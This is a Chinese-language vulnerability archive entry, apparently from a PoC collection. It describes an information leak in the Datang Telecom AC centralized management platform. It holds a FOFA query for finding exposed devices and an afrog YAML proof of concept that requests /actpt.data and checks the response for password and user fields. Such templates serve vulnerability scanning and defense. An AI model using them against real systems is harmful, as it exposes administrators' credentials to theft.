---
title: 'datang-ac-disclosure: 大唐电信AC集中管理平台信息泄漏'
cve: ''
severity: 高危
type: ''
vendor: ''
product: datang-ac-disclosure
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/datang-ac-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/0ReDiBkkb_oQcl5vLvvcwkdSi8aBYk3PqLXWK327STTwTOoSYb9TjtFAEBzAe8j-qfz5IMLMrQ-XsraUS8TXeZiOlfXz2qRO16xyYPVPHPbXCLAeGtUVcJ9dxQOn
references:
- https://github.com/zan8in/wy876-POC/blob/main/%E5%A4%A7%E5%94%90%E7%94%B5%E4%BF%A1/%E5%A4%A7%E5%94%90%E7%94%B5%E4%BF%A1AC%E9%9B%86%E4%B8%AD%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17805680.html
- https://blog.csdn.net/2301_80115097/article/details/137101641
- https://cn-sec.com/archives/2164925.html
- https://www.ddpoc.com/DVB-2023-5362.html
- https://blog.csdn.net/jjjj1029056414/article/details/135155552
- https://github.com/FeiNiao/Datang-Telecom-AC-Management-Platform-Weak-Password-Login-and-Information-Leakage
- https://cn-sec.com/archives/2150989.html
- https://blog.csdn.net/zkaqlaoniao/article/details/134182810
- https://cn-sec.com/archives/2167530.html
- https://cn-sec.com/archives/2155386.html
- https://stack.chaitin.com/poc/detail/4012
---

# datang-ac-disclosure: 大唐电信AC集中管理平台信息泄漏

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0ReDiBkkb_oQcl5vLvvcwkdSi8aBYk3PqLXWK327STTwTOoSYb9TjtFAEBzAe8j-qfz5IMLMrQ-XsraUS8TXeZiOlfXz2qRO16xyYPVPHPbXCLAeGtUVcJ9dxQOn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：datang-ac-disclosure
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

页面搜一下sec_pwd，有可能会暴露密码信息fofa: app="大唐电信AC集中管理平台"

## PoC

```yaml
id: datang-ac-disclosure

info:
  name: 大唐电信AC集中管理平台信息泄漏
  author: zan8in
  severity: high
  verified: true
  description: |-
    页面搜一下sec_pwd，有可能会暴露密码信息
    fofa: app="大唐电信AC集中管理平台"
  tags: datang,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /actpt.data
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"sec_pwd":') &&
      response.body.bcontains(b'"http_passwd":') &&
      response.body.bcontains(b'"user_info":')
expression: r0()
```

独立文件：[`pocs/2025/2025_datang-ac-disclosure-大唐电信ac集中管理平台信息泄漏.yaml`](../../pocs/2025/2025_datang-ac-disclosure-大唐电信ac集中管理平台信息泄漏.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/datang-ac-disclosure.yaml
- https://github.com/zan8in/wy876-POC/blob/main/%E5%A4%A7%E5%94%90%E7%94%B5%E4%BF%A1/%E5%A4%A7%E5%94%90%E7%94%B5%E4%BF%A1AC%E9%9B%86%E4%B8%AD%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17805680.html
- https://blog.csdn.net/2301_80115097/article/details/137101641
- https://cn-sec.com/archives/2164925.html
- https://www.ddpoc.com/DVB-2023-5362.html
- https://blog.csdn.net/jjjj1029056414/article/details/135155552
- https://github.com/FeiNiao/Datang-Telecom-AC-Management-Platform-Weak-Password-Login-and-Information-Leakage
- https://cn-sec.com/archives/2150989.html
- https://blog.csdn.net/zkaqlaoniao/article/details/134182810
- https://cn-sec.com/archives/2167530.html
- https://cn-sec.com/archives/2155386.html
- https://stack.chaitin.com/poc/detail/4012
